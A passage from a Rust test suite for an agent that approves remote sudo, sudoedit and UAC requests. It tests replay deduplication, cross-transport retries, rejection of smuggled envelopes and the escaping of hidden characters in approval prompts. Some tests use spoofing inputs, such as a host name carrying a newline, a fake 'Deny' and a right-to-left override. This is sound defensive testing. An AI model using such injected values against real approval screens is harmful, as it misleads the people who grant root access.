        socket_path,
    };
    use std::{os::unix::fs::PermissionsExt as _, sync::Arc};

    use clap::Parser as _;
    use oshioki_agent::secret_store::MemoryStore;
    use oshioki_agent::{
        SignerKind,
        ledger_gate::{ApprovalReady, Gate},
    };
    use oshioki_protocol::{
        EnvEntryV1, RequestEnvelopeV1, RequestV1, VERSION_V1, encode_base64url,
    };
    use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
    use tokio::sync::mpsc;

    mod biometric_fixture_socket;
    mod direct_lane;
    mod ledger_lanes;

    /// One test decision, distinct per request id so a relayed answer can be
    /// told apart from a freshly minted one.
    fn test_decision(request_id: &str) -> oshioki_protocol::DecisionV1 {
        oshioki_protocol::DecisionV1::Deny(oshioki_protocol::DenyV1 {
            version: VERSION_V1,
            request_id: request_id.to_owned(),
            device_fingerprint: "fingerprint".into(),
            signature: None,
        })
    }

    #[test]
    fn request_admission_is_bounded_and_deduplicates_answered_ids() {
        let admission = RequestAdmission::new();
        let body = payload_hash(b"one body");
        let mut leases = Vec::new();
        for index in 0..MAX_IN_FLIGHT_REQUESTS {
            let permit = admission.reserve().expect("capacity should be available");
            let Claim::Owner(lease) = permit.claim(&format!("request-{index}"), body) else {
                panic!("an unclaimed id belongs to the lane that claims it");
            };
            lease.answered(RequestOutcome::Unanswered);
            leases.push(lease);
        }
        assert!(admission.reserve().is_none());

        drop(leases.pop());
        let duplicate = admission.reserve().expect("one slot was released");
        assert!(matches!(
            duplicate.claim("request-0", body),
            Claim::Duplicate
        ));
        let replacement = admission.reserve().expect("duplicate released its slot");
        assert!(matches!(
            replacement.claim("replacement", body),
            Claim::Owner(_)
        ));
    }

    #[tokio::test]
    async fn unreviewed_handoff_answers_the_claim_and_redelivery_cannot_prompt() {
        let gate = Arc::new(Gate::default());
        let viewer = gate.connect().unwrap();
        let attempt = viewer.begin_unlock(viewer.may_prepare().unwrap()).unwrap();
        let admission = RequestAdmission {
            gate: Some(gate.clone()),
            ..RequestAdmission::new()
        };
        let body = payload_hash(b"one body");
        let Claim::Owner(mut lease) = admission.reserve().unwrap().claim("held", body) else {
            panic!("first delivery owns its claim");
        };
        lease.register_prompt();
        let Claim::Attach(mut retry) = admission.reserve().unwrap().claim("held", body) else {
            panic!("second transport must attach");
        };
        let oshioki_agent::ledger_gate::Phase::Handoff(token, _) = viewer.phase() else {
            panic!("the request must be held");
        };
        viewer.handoff_action(token, true);
        assert_eq!(lease.readiness(now() + 30).await, ApprovalReady::Unreviewed);
        // A transport that dies before normal resolution must also consume
        // a held claim, so a redelivery cannot raise an unreviewed prompt.
        drop(lease);
        assert!(matches!(retry.wait(now() + 30).await, Relay::Answer(result)
            if matches!(*result, RequestOutcome::Unanswered)));
        assert!(!gate.finish_unlock(attempt, true, oshioki_agent::ledger_gate::Sheet::Touched));
        assert!(matches!(
            admission.reserve().unwrap().claim("held", body),
            Claim::Duplicate
        ));
    }

    /// #64 at the layer the drop happened: the socket lane holds the request
    /// while its prompt is up, the hook's acknowledgement wait expires, and
    /// the same request arrives again through NATS. The retry attaches to the
    /// one decision instead of being discarded, and only once that decision
    /// exists is the id a replay.
    #[tokio::test]
    async fn a_retry_on_another_transport_attaches_to_the_in_flight_decision() {
        let admission = RequestAdmission::new();
        let body = payload_hash(b"one body");
        let Claim::Owner(owner) = admission
            .reserve()
            .expect("capacity should be available")
            .claim("request-late-ack", body)
        else {
            panic!("an unclaimed id belongs to the lane that claims it");
        };
        let Claim::Attach(mut waiter) = admission
            .reserve()
            .expect("capacity should be available")
            .claim("request-late-ack", body)
        else {
            panic!("a retry for an in-flight request must attach to it");
        };
        assert!(
            matches!(
                admission
                    .reserve()
                    .expect("capacity should be available")
                    .claim("request-late-ack", body),
                Claim::Duplicate
            ),
            "the hook falls back once: one waiter, so a replay flood holds no work slots"
        );

        let decision = test_decision("request-late-ack");
        owner.answered(RequestOutcome::Command(Box::new(decision.clone())));
        match waiter.wait(now() + 60).await {
            Relay::Answer(outcome) => match outcome.as_ref() {
                RequestOutcome::Command(relayed) => assert_eq!(relayed.as_ref(), &decision),
                other => panic!("expected the owner's decision, got {other:?}"),
            },
            _ => panic!("the owner answered; the retry must see that answer"),
        }

        assert!(
            matches!(
                admission
                    .reserve()
                    .expect("capacity should be available")
                    .claim("request-late-ack", body),
                Claim::Duplicate
            ),
            "an answered request stays answered: a replay raises nothing"
        );
    }

    /// Attachment is bound to the body that claimed the id, not to the id
    /// alone: a different payload under a claimed id decides nothing and
    /// relays nothing.
    #[test]
    fn a_different_body_under_a_claimed_id_is_discarded() {
        let admission = RequestAdmission::new();
        let Claim::Owner(_owner) = admission
            .reserve()
            .expect("capacity should be available")
            .claim("request-1", payload_hash(b"the claimed body"))
        else {
            panic!("an unclaimed id belongs to the lane that claims it");
        };
        assert!(matches!(
            admission
                .reserve()
                .expect("capacity should be available")
                .claim("request-1", payload_hash(b"a different body")),
            Claim::Duplicate
        ));
    }

    /// A lane that dies without answering owes the request nothing: the
    /// waiting retry learns the claim was abandoned and takes it over, so a
    /// request nobody answered is still answerable.
    #[tokio::test]
    async fn a_lane_that_dies_without_answering_leaves_the_request_claimable() {
        let admission = RequestAdmission::new();
        let body = payload_hash(b"one body");
        let Claim::Owner(owner) = admission
            .reserve()
            .expect("capacity should be available")
            .claim("request-abandoned", body)
        else {
            panic!("an unclaimed id belongs to the lane that claims it");
        };
        let Claim::Attach(mut waiter) = admission
            .reserve()
            .expect("capacity should be available")
            .claim("request-abandoned", body)
        else {
            panic!("a retry for an in-flight request must attach to it");
        };
        drop(owner);
        assert!(matches!(waiter.wait(now() + 60).await, Relay::Abandoned));
        assert!(matches!(
            waiter.reclaim("request-abandoned", body),
            Claim::Owner(_)
        ));
    }

    /// And when another delivery took the abandoned request over first, the
    /// waiter attaches to that new owner instead of being left with nothing
    /// to deliver: whichever transport the hook is listening on still gets
    /// the answer.
    #[tokio::test]
    async fn a_waiter_attaches_to_whoever_took_the_abandoned_request_over() {
        let admission = RequestAdmission::new();
        let body = payload_hash(b"one body");
        let Claim::Owner(owner) = admission
            .reserve()
            .expect("capacity should be available")
            .claim("request-taken-over", body)
        else {
            panic!("an unclaimed id belongs to the lane that claims it");
        };
        let Claim::Attach(mut waiter) = admission
            .reserve()
            .expect("capacity should be available")
            .claim("request-taken-over", body)
        else {
            panic!("a retry for an in-flight request must attach to it");
        };
        drop(owner);
        assert!(matches!(waiter.wait(now() + 60).await, Relay::Abandoned));

        let Claim::Owner(successor) = admission
            .reserve()
            .expect("capacity should be available")
            .claim("request-taken-over", body)
        else {
            panic!("an abandoned request belongs to the next lane that claims it");
        };
        let Claim::Attach(mut waiter) = waiter.reclaim("request-taken-over", body) else {
            panic!("the waiter must attach to the lane that now holds the request");
        };
        let decision = test_decision("request-taken-over");
        successor.answered(RequestOutcome::Command(Box::new(decision.clone())));
        match waiter.wait(now() + 60).await {
            Relay::Answer(outcome) => match outcome.as_ref() {
                RequestOutcome::Command(relayed) => assert_eq!(relayed.as_ref(), &decision),
                other => panic!("expected the successor's decision, got {other:?}"),
            },
            _ => panic!("the successor answered; the waiter must see that answer"),
        }
    }

    /// The same reconciliation across the real socket lane: the socket holds
    /// the request with its prompt up, the hook falls back to NATS with the
    /// same envelope, and both transports carry the one signed decision the
    /// one prompt produced.
    #[tokio::test]
    async fn a_late_socket_acknowledgement_leaves_the_nats_retry_answerable() {
        let dir = socket_test_dir("late-ack");
        let store = MemoryStore::new();
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::generate_to_with(
                &dir.join("agent.json"),
                SignerKind::Software,
                &store,
            )
            .unwrap(),
        );
        let mut request = request_for_log_probe();
        request.request_id = "request-late-ack".into();
        request.issued_at = now();
        request.expires_at = now() + 60;
        let envelope = sealed_envelope_bytes(&identity, &request);
        let body = payload_hash(&request.raw_json().unwrap());

        let (answers, lines) = mpsc::channel(8);
        let decider = Decider::Prompt(Prompter::new(lines));
        let admission = RequestAdmission::new();
        // Even at the network limit the socket can acknowledge and sign.
        let network: Vec<_> = (0..6)
            .map(|index| admission.reserve_network(&format!("host-{index}")).unwrap())
            .collect();
        assert!(admission.reserve_network("another").is_none());
        let permit = admission.reserve().expect("capacity should be available");
        let (mut hook_side, agent_side) = tokio::net::UnixStream::pair().unwrap();
        let socket_identity = std::sync::Arc::clone(&identity);
        let serve = tokio::spawn(async move {
            super::handle_socket(agent_side, &socket_identity, &decider, permit).await
        });

        let frame = oshioki_protocol::socket_v1::encode_frame(&envelope).unwrap();
        hook_side.write_all(&frame).await.unwrap();
        let acknowledgement: oshioki_protocol::AliveV1 =
            serde_json::from_slice(&read_socket_frame(&mut hook_side).await).unwrap();
        acknowledgement.validate(&request.request_id).unwrap();

        drop(network);
        // The hook's acknowledgement wait had already expired, so the same
        // request is now in flight on NATS as well.
        let Claim::Attach(mut waiter) = admission
            .reserve()
            .expect("capacity should be available")
            .claim(&request.request_id, body)
        else {
            panic!("the NATS retry must attach to the socket lane's decision");
        };

        // One prompt is up; answering it is the only decision made here.
        let feeder = tokio::spawn(async move {
            while answers.send("y".to_owned()).await.is_ok() {
                tokio::time::sleep(std::time::Duration::from_millis(20)).await;
            }
        });
        let relayed = waiter.wait(request.expires_at).await;
        let verdict: oshioki_protocol::DecisionV1 =
            serde_json::from_slice(&read_socket_frame(&mut hook_side).await).unwrap();
        serve.await.unwrap().unwrap();
        feeder.abort();

        match relayed {
            Relay::Answer(outcome) => match outcome.as_ref() {
                RequestOutcome::Command(decision) => assert_eq!(decision.as_ref(), &verdict),
                other => panic!("expected the socket lane's decision, got {other:?}"),
            },
            _ => panic!("the NATS retry must receive the decision the prompt produced"),
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Read one length-delimited frame from a connected hook-side socket.
    async fn read_socket_frame(stream: &mut tokio::net::UnixStream) -> Vec<u8> {
        let mut prefix = [0u8; oshioki_protocol::socket_v1::FRAME_LEN_BYTES];
        stream.read_exact(&mut prefix).await.unwrap();
        let len = usize::try_from(u32::from_be_bytes(prefix)).unwrap();
        let mut payload = vec![0u8; len];
        stream.read_exact(&mut payload).await.unwrap();
        payload
    }

    #[test]
    fn network_slots_follow_live_deliveries_only() {
        let admission = RequestAdmission::new();
        assert!(admission.reserve_network(&"x".repeat(256)).is_none());
        for _ in 0..20 {
            let _command = admission.reserve_network("host").unwrap();
            let _authentication = admission.reserve_network("host").unwrap();
            let _third = admission.reserve_network("host").unwrap();
            let _fourth = admission.reserve_network("host").unwrap();
            assert!(admission.reserve_network("host").is_none());
        }
        assert!(admission.network.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn network_delivery_survives_a_brief_burst() {
        let dir = socket_test_dir("burst");
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::generate_to_with(
                &dir.join("agent.json"),
                SignerKind::Software,
                &MemoryStore::new(),
            )
            .unwrap(),
        );
        let (_sender, receiver) = mpsc::channel(1);
        let decider = std::sync::Arc::new(Decider::Prompt(Prompter::new(receiver)));
        let admission = RequestAdmission::new();
        let mut request = request_for_log_probe();
        request.issued_at = now();
        request.expires_at = request.issued_at + 60;
        let held: Vec<_> = (0..4)
            .map(|_| admission.reserve_network(&request.host).unwrap())
            .collect();
        let payload = sealed_envelope_bytes(&identity, &request);
        dispatch_nats_request(
            &format!("oshioki.request.{}", request.request_id),
            &payload,
            &identity,
            &decider,
            None,
            &admission,
        );
        assert!(admission.request_ids.lock().unwrap().is_empty());
        drop(held);
        // Wait for the queued delivery to finish admission, independent of
        // how long the prompt remains open.
        let slots = admission.retry_slots.as_ref().unwrap();
        let _drained =
            tokio::time::timeout(std::time::Duration::from_secs(2), slots.acquire_many(6))
                .await
                .unwrap()
                .unwrap();
        assert!(
            admission
                .request_ids
                .lock()
                .unwrap()
                .contains_key(&request.request_id)
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn network_limits_leave_two_socket_slots() {
        let dir = socket_test_dir("flood");
        let store = MemoryStore::new();
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::generate_to_with(
                &dir.join("agent.json"),
                oshioki_agent::SignerKind::Software,
                &store,
            )
            .unwrap(),
        );
        let (_sender, receiver) = mpsc::channel(1);
        let decider = std::sync::Arc::new(Decider::Prompt(Prompter::new(receiver)));
        let admission = std::sync::Arc::new(RequestAdmission::new());
        for index in 0..(MAX_IN_FLIGHT_REQUESTS * 4) {
            let mut request = request_for_log_probe();
            request.request_id = format!("encrypted-flood-{index}");
            request.issued_at = now();
            request.expires_at = request.issued_at + oshioki_protocol::MAX_REQUEST_LIFETIME_SECS;
            let payload = sealed_envelope_bytes(&identity, &request);
            dispatch_nats_request(
                &format!("oshioki.request.{}", request.request_id),
                &payload,
                &identity,
                &decider,
                None,
                &admission,
            );
        }
        assert_eq!(admission.request_ids.lock().unwrap().len(), 4);
        assert_eq!(
            admission.retry_slots.as_ref().unwrap().available_permits(),
            0
        );
        for index in 0..12 {
            let mut request = request_for_log_probe();
            request.host = format!("host-{index}");
            request.request_id = format!("other-{index}");
            request.issued_at = now();
            request.expires_at = request.issued_at + oshioki_protocol::MAX_REQUEST_LIFETIME_SECS;
            let payload = sealed_envelope_bytes(&identity, &request);
            dispatch_nats_request(
                &format!("oshioki.request.{}", request.request_id),
                &payload,
                &identity,
                &decider,
                None,
                &admission,
            );
        }
        assert_eq!(admission.request_ids.lock().unwrap().len(), 6);
        let _local_one = admission.reserve().unwrap();
        let _local_two = admission.reserve().unwrap();
        assert!(admission.reserve().is_none());
        let slots = admission.retry_slots.as_ref().unwrap();
        let _drained =
            tokio::time::timeout(std::time::Duration::from_secs(2), slots.acquire_many(6))
                .await
                .unwrap()
                .unwrap();
        assert_eq!(admission.request_ids.lock().unwrap().len(), 6);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn invalid_and_foreign_envelopes_do_not_poison_request_id_dedupe() {
        let dir = socket_test_dir("dedupe");
        let store = MemoryStore::new();
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::generate_to_with(
                &dir.join("agent.json"),
                oshioki_agent::SignerKind::Software,
                &store,
            )
            .unwrap(),
        );
        let (_sender, receiver) = mpsc::channel(1);
        let decider = std::sync::Arc::new(Decider::Prompt(Prompter::new(receiver)));
        let admission = std::sync::Arc::new(RequestAdmission::new());
        let mut request = request_for_log_probe();
        request.request_id = "claim-after-rejection".into();
        request.issued_at = now();
        request.expires_at = request.issued_at + oshioki_protocol::MAX_REQUEST_LIFETIME_SECS;

        let mut invalid: RequestEnvelopeV1 =
            serde_json::from_slice(&sealed_envelope_bytes(&identity, &request)).unwrap();
        invalid.issued_at = now() + oshioki_protocol::MAX_REQUEST_ISSUANCE_SKEW_SECS + 1;
        invalid.expires_at = invalid.issued_at + oshioki_protocol::MAX_REQUEST_LIFETIME_SECS;
        dispatch_nats_request(
            &format!("oshioki.request.{}", request.request_id),
            &serde_json::to_vec(&invalid).unwrap(),
            &identity,
            &decider,
            None,
            &admission,
        );
        assert!(admission.request_ids.lock().unwrap().is_empty());

        let foreign =
            oshioki_agent::Identity::from_material([0x44; 32], [0x55; 32], [0x66; 32]).unwrap();
        dispatch_nats_request(
            &format!("oshioki.request.{}", request.request_id),
            &sealed_envelope_bytes(&foreign, &request),
            &identity,
            &decider,
            None,
            &admission,
        );
        assert!(admission.request_ids.lock().unwrap().is_empty());

        dispatch_nats_request(
            &format!("oshioki.request.{}", request.request_id),
            &sealed_envelope_bytes(&identity, &request),
            &identity,
            &decider,
            None,
            &admission,
        );
        assert_eq!(admission.request_ids.lock().unwrap().len(), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn approval_window_keeps_the_full_execution_payload_visible() {
        use oshioki_agent::approval_view::ApprovalView;

        let mut request = request_for_reason();
        request.command = "/usr/bin/printf".into();
        request.argv = vec!["printf".into(), "a b".into(), "x".repeat(4096)];
        request.cwd = r"C:\Windows".into();
        request.session = Some("caller label".into());
        request.env = vec![
            EnvEntryV1 {
                name: "PATH".into(),
                value: "one".into(),
            },
            EnvEntryV1 {
                name: "PATH".into(),
                value: "two".into(),
            },
        ];
        let view = ApprovalView::command(&request);
        assert_eq!(view.title, "Run as administrator on host.example");
        assert!(
            view.command
                .starts_with("Executable  /usr/bin/printf\nArguments  printf 'a b' ")
        );
        assert!(view.command.ends_with(&request.argv[2]));
        assert!(
            view.details
                .contains(&("Working folder".into(), r"C:\Windows".into()))
        );
        assert!(
            view.details
                .contains(&("Requester’s label".into(), "caller label".into()))
        );
        assert!(
            view.details
                .contains(&("Requested by".into(), "eric (UID 1000)".into()))
        );
        assert!(view.details.contains(&(
            "Target account".into(),
            "UID 0 · root on Unix · SYSTEM on Windows".into()
        )));
        assert!(view.warning.is_empty());
        assert_eq!(view.environment_label, "Environment (2)");
        assert_eq!(view.environment, "PATH=one\nPATH=two");
    }

    #[test]
    fn approval_window_keeps_untrusted_names_out_of_chrome() {
        use oshioki_agent::approval_view::ApprovalView;

        let mut request = request_for_reason();
        request.runas_uid = 1001;
        request.host = "host\nDeny\u{202e}".into();
        request.session = Some("Touch ID ready".into());
        request.env = vec![EnvEntryV1 {
            name: "A=B".into(),
            value: "value\u{200b}".into(),
        }];
        let view = ApprovalView::command(&request);
        assert_eq!(view.title, "Run as UID 1001");
        assert!(
            view.details
                .contains(&("Host".into(), r"host\u{000a}Deny\u{202e}".into()))
        );
        assert!(
            view.details
                .contains(&("Requester’s label".into(), "Touch ID ready".into()))
        );
        assert_eq!(view.environment, r"'A=B'=value\u{200b}");
        assert_eq!(view.warning, "Hidden characters are shown as escapes.");

        request.host = "W".repeat(22);
        assert!(
            ApprovalView::command(&request)
                .details
                .contains(&("Host".into(), request.host))
        );
    }

    #[test]
    fn approval_window_identifies_sudo_context_and_its_status() {
        use oshioki_agent::approval_view::ApprovalView;

        let mut request = auth_request_for_tests();
        let view = ApprovalView::authentication(&request);
        assert_eq!(view.title, "Authenticate sudo on host.example");
        assert_eq!(view.command_label, "Command from host (context only)");
        assert_eq!(view.command, "truncated: apt upgrade (+2 more arguments)");
        assert_eq!(view.warning, "Host supplied a partial command.");
        assert_eq!(
            view.signature_scope,
            "Authenticates only this sudo session."
        );
        assert!(
            view.details
                .contains(&("Sudo account".into(), "root (UID 0)".into()))
        );
        assert!(
            view.details
                .contains(&("Requested by".into(), "eric (UID 1000)".into()))
        );
        request.submitted.invocation = oshioki_protocol::AuthInvocationV1::Unavailable;
        assert_eq!(
            ApprovalView::authentication(&request).command,
            "unavailable"
        );
    }

    #[test]
    fn approval_window_and_terminal_distinguish_sudoedit_requests() {
        use oshioki_agent::approval_view::ApprovalView;
        use oshioki_protocol::v1::{EDIT_VERSION, EditContext, ExecutionContext};

        let mut request = request_for_reason();
        request.version = EDIT_VERSION;
        request.command = "/usr/bin/less".into();
        request.argv = vec!["/usr/bin/less".into(), "--".into(), "/etc/sudoers".into()];
        request.execution = Some(ExecutionContext {
            edit: Some(EditContext {
                files: vec!["/etc/sudoers".into()],
                editor_argv: vec!["/usr/bin/less".into()],
                follow_symlinks: false,
            }),
            ..ExecutionContext::default()
        });
        let view = ApprovalView::command(&request);
        assert_eq!(
            view.prompt_kind,
            oshioki_agent::approval_view::PromptKind::FileEdit
        );
        assert_eq!(view.title, "Edit file as root on host.example");
        assert_eq!(view.command_label, "File to write as root");
        assert_eq!(view.command, "/etc/sudoers");
        assert!(
            view.warning
                .contains("even a read-only viewer grants full write access to this path")
        );
        assert_eq!(view.signature_scope, "Signs only this file edit.");
        assert!(
            view.details
                .contains(&("Editor (as eric)".into(), "/usr/bin/less".into()))
        );
        assert!(
            view.details
                .contains(&("Target account".into(), "UID 0 · root".into()))
        );
        let reason = approval_reason(&request);
        assert!(reason.contains("sudoedit"), "{reason}");
        assert!(reason.contains("/etc/sudoers"), "{reason}");
        let terminal = super::terminal_approval_summary(&request);
        assert!(terminal.contains("sudoedit on host.example"), "{terminal}");
        assert!(terminal.contains("files: /etc/sudoers"), "{terminal}");
        assert!(
            terminal.contains("editor (as eric): /usr/bin/less"),
            "{terminal}"
        );

        // Multi-file non-root with follow_symlinks.
        request.runas_uid = 33;
        request.command = "/usr/bin/vim".into();
        request.argv = vec![
            "/usr/bin/vim".into(),
            "-u".into(),
            "NONE".into(),
            "--".into(),
            "/etc/a".into(),
            "/etc/b".into(),
        ];
        request.execution = Some(ExecutionContext {
            runas_gid: Some(33),
            edit: Some(EditContext {
                files: vec!["/etc/a".into(), "/etc/b".into()],
                editor_argv: vec!["/usr/bin/vim".into(), "-u".into(), "NONE".into()],
                follow_symlinks: true,
            }),
            ..ExecutionContext::default()
        });
        let multi = ApprovalView::command(&request);
        assert_eq!(multi.title, "Edit 2 files as UID 33 on host.example");
        assert_eq!(multi.command_label, "Files to write as UID 33");
        assert!(multi.command.starts_with("/etc/a\n/etc/b\n"));
        assert!(multi.command.contains("GID 33"));
        assert!(
            multi
                .command
                .contains("Follows symbolic links when opening target files")
        );
        assert_eq!(multi.signature_scope, "Signs only editing these 2 files.");
    }

    #[test]
    fn approval_window_and_terminal_show_resolved_editor_when_argv0_differs() {
        use oshioki_agent::approval_view::ApprovalView;
        use oshioki_protocol::v1::{EDIT_VERSION, EditContext, ExecutionContext};

        // Bare SUDO_EDITOR=vim: resolved binary differs from editor_argv[0].
        let mut request = request_for_reason();
        request.version = EDIT_VERSION;
        request.runas_uid = 0;
        request.command = "/usr/bin/vim".into();
        request.argv = vec![
            "vim".into(),
            "-u".into(),
            "NONE".into(),
            "--".into(),
            "/etc/hosts".into(),
        ];
        request.execution = Some(ExecutionContext {
            edit: Some(EditContext {
                files: vec!["/etc/hosts".into()],
                editor_argv: vec!["vim".into(), "-u".into(), "NONE".into()],
                follow_symlinks: false,
            }),
            ..ExecutionContext::default()
        });
        let bare_view = ApprovalView::command(&request);
        assert!(
            bare_view.details.contains(&(
                "Editor (as eric)".into(),
                "/usr/bin/vim (argv vim -u NONE)".into(),
            )),
            "{:?}",
            bare_view.details
        );
        let bare_reason = approval_reason(&request);
        assert!(
            bare_reason.contains("/usr/bin/vim (argv vim -u NONE)"),
            "{bare_reason}"
        );
        let bare_terminal = super::terminal_approval_summary(&request);
        assert!(
            bare_terminal.contains("editor (as eric): /usr/bin/vim (argv vim -u NONE)"),
            "{bare_terminal}"
        );
    }

    fn auth_request_for_tests() -> oshioki_protocol::AuthRequestV1 {
        oshioki_protocol::AuthRequestV1 {
            message_type: oshioki_protocol::AUTH_REQUEST_TYPE.into(),
            version: oshioki_protocol::AUTH_WIRE_VERSION,
            request_id: "auth-1".into(),
            nonce: encode_base64url(&[3; 16]),
            issued_at: now(),
            expires_at: now() + 70,
            trusted: oshioki_protocol::TrustedAuthContextV1 {
                host: "host.example".into(),
                service: "sudo".into(),
                pam_user: "root".into(),
                pam_uid: 0,
                invoking_uid: 1000,
                invoking_user: Some("eric".into()),
                tty: Some("/dev/pts/3".into()),
            },
            submitted: oshioki_protocol::SubmittedAuthContextV1 {
                session: None,
                agent_label: None,
                reason: None,
                origin: None,
                invocation: oshioki_protocol::AuthInvocationV1::Truncated {
                    command: None,
                    argv: vec!["apt".into(), "upgrade".into()],
                    cwd: None,
                    omitted_args: Some(2),
                },
            },
        }
    }

    fn auth_envelope_bytes(
        identity: &oshioki_agent::Identity,
        request: &oshioki_protocol::AuthRequestV1,
    ) -> Vec<u8> {
        let raw = request.raw_json().unwrap();
        let sealed = oshioki_protocol::seal_v1(&raw, &identity.device_record("test")).unwrap();
        let envelope = oshioki_protocol::AuthEnvelopeV1 {
            message_type: oshioki_protocol::AUTH_ENVELOPE_TYPE.into(),
            version: oshioki_protocol::AUTH_WIRE_VERSION,
            request_id: request.request_id.clone(),
            host: request.trusted.host.clone(),
            issued_at: request.issued_at,
            expires_at: request.expires_at,
            sealed: vec![sealed],
        };
        envelope.validate().unwrap();
        serde_json::to_vec(&envelope).unwrap()
    }

    /// A Linux agent holds a software key, so it is exactly the device that
    /// must never answer an authentication — even when the envelope was
    /// sealed to its own fingerprint. It never reaches admission, so it
    /// spends no work and claims no request id.
    #[tokio::test]
    async fn a_software_agent_never_answers_an_authentication_envelope() {
        let dir = socket_test_dir("auth-software");
        let store = MemoryStore::new();
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::generate_to_with(
                &dir.join("agent.json"),
                oshioki_agent::SignerKind::Software,
                &store,
            )
            .unwrap(),
        );
        let (_sender, receiver) = mpsc::channel(1);
        let decider = std::sync::Arc::new(Decider::Prompt(Prompter::new(receiver)));
        let admission = std::sync::Arc::new(RequestAdmission::new());
        let payload = auth_envelope_bytes(&identity, &auth_request_for_tests());
        dispatch_nats_request(
            "oshioki.auth.auth-1",
            &payload,
            &identity,
            &decider,
            None,
            &admission,
        );
        assert!(admission.request_ids.lock().unwrap().is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// An envelope type this build does not implement is dropped, not
    /// guessed at, and the legacy lane it is not addressed to never sees it.
    #[tokio::test]
    async fn an_unknown_envelope_type_is_ignored() {
        let dir = socket_test_dir("auth-unknown");
        let store = MemoryStore::new();
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::generate_to_with(
                &dir.join("agent.json"),
                oshioki_agent::SignerKind::Software,
                &store,
            )
            .unwrap(),
        );
        let (_sender, receiver) = mpsc::channel(1);
        let decider = std::sync::Arc::new(Decider::Prompt(Prompter::new(receiver)));
        let admission = std::sync::Arc::new(RequestAdmission::new());
        let mut envelope: serde_json::Value =
            serde_json::from_slice(&auth_envelope_bytes(&identity, &auth_request_for_tests()))
                .unwrap();
        envelope["type"] = serde_json::json!("sudo_something_else");
        dispatch_nats_request(
            "oshioki.auth.auth-1",
            &serde_json::to_vec(&envelope).unwrap(),
            &identity,
            &decider,
            None,
            &admission,
        );
        assert!(admission.request_ids.lock().unwrap().is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Cross-lane subject smuggling is rejected before opening any envelope:
    /// a command envelope on `oshioki.uac.*` or `oshioki.auth.*`, or a UAC/auth
    /// envelope on `oshioki.request.*`, is dropped immediately.
    #[tokio::test]
    async fn cross_lane_subject_and_envelope_mismatch_is_rejected() {
        let dir = socket_test_dir("cross-lane");
        let store = MemoryStore::new();
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::generate_to_with(
                &dir.join("agent.json"),
                oshioki_agent::SignerKind::Software,
                &store,
            )
            .unwrap(),
        );
        let (_sender, receiver) = mpsc::channel(1);
        let decider = std::sync::Arc::new(Decider::Prompt(Prompter::new(receiver)));
        let admission = std::sync::Arc::new(RequestAdmission::new());
        let mut request = request_for_log_probe();
        request.request_id = "smuggle-1".into();
        request.issued_at = now();
        request.expires_at = request.issued_at + 60;
        let cmd_payload = sealed_envelope_bytes(&identity, &request);

        for wrong_subject in [
            "oshioki.auth.smuggle-1",
            "oshioki.uac.smuggle-1",
            "oshioki.other.smuggle-1",
        ] {
            dispatch_nats_request(
                wrong_subject,
                &cmd_payload,
                &identity,
                &decider,
                None,
                &admission,
            );
            assert!(
                admission.request_ids.lock().unwrap().is_empty(),
                "wrong subject {wrong_subject} must not admit command envelope"
            );
        }

        // Valid subject admits the command envelope normally.
        dispatch_nats_request(
            "oshioki.request.smuggle-1",
            &cmd_payload,
            &identity,
            &decider,
            None,
            &admission,
        );
        assert_eq!(admission.request_ids.lock().unwrap().len(), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn uac_terminal_prompt_distinguishes_approve_deny_and_skip() {
        for (answer, expected) in [
            ("y", super::UacAnswer::Approve),
            ("n", super::UacAnswer::Deny),
            ("", super::UacAnswer::Skipped),
            ("other", super::UacAnswer::Skipped),
        ] {
            let (tx, rx) = mpsc::channel(1);
            let prompter = Prompter::new(rx);
            let asked =
                tokio::spawn(
                    async move { prompter.ask_uac("uac-1", "summary\n", now() + 30).await },
                );
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
            tx.send(answer.to_owned()).await.unwrap();
            assert_eq!(asked.await.unwrap().unwrap(), expected, "{answer:?}");
        }
    }

    /// `--auto` answers the command lane and nothing else. Auto-signing a
    /// sudo authentication would hand the host a passwordless root prompt,
    /// which is the outcome this lane exists to prevent.
    #[tokio::test]
    async fn auto_never_answers_an_authentication() {
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::from_material([0x11; 32], [0x22; 32], [0x33; 32]).unwrap(),
        );
        let request = auth_request_for_tests();
        let opened = oshioki_protocol::OpenedAuthRequestV1 {
            raw: request.raw_json().unwrap(),
            request,
            recipients: vec![],
        };
        for answer in [true, false] {
            assert!(
                decide_authentication(&identity, &Decider::Auto(answer), &opened, None)
                    .await
                    .unwrap()
                    .into_signed()
                    .is_none()
            );
        }
    }

    /// The only affirmative answer is an empty line. Anything else, and the
    /// deadline, publish nothing — which is how the host is told to ask for
    /// a password instead.
    #[tokio::test]
    async fn only_an_empty_line_authenticates() {
        for (answer, authenticates) in [("", true), ("y", false), ("n", false), ("no", false)] {
            let (sender, receiver) = mpsc::channel(1);
            let prompter = Prompter::new(receiver);
            // Lines typed before the prompt appeared are discarded, so the
            // answer has to arrive after the prompt is up, as at a terminal.
            let asked = tokio::spawn(async move {
                prompter
                    .ask_authentication("auth-1", "summary\n", now() + 30)
                    .await
            });
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
            sender.send(answer.to_owned()).await.unwrap();
            let decided = asked.await.unwrap().unwrap();
            let expected = if authenticates {
                AuthenticationAnswer::Authenticate
            } else {
                AuthenticationAnswer::Skipped
            };
            assert_eq!(decided, expected, "{answer:?}");
        }
    }

    /// The prompt says what is being authenticated and offers exactly one
    /// action. No refusal is offered because none can be sent.
    #[test]
    fn the_authentication_prompt_offers_only_the_affirmative() {
        let summary = authentication_summary(&auth_request_for_tests());
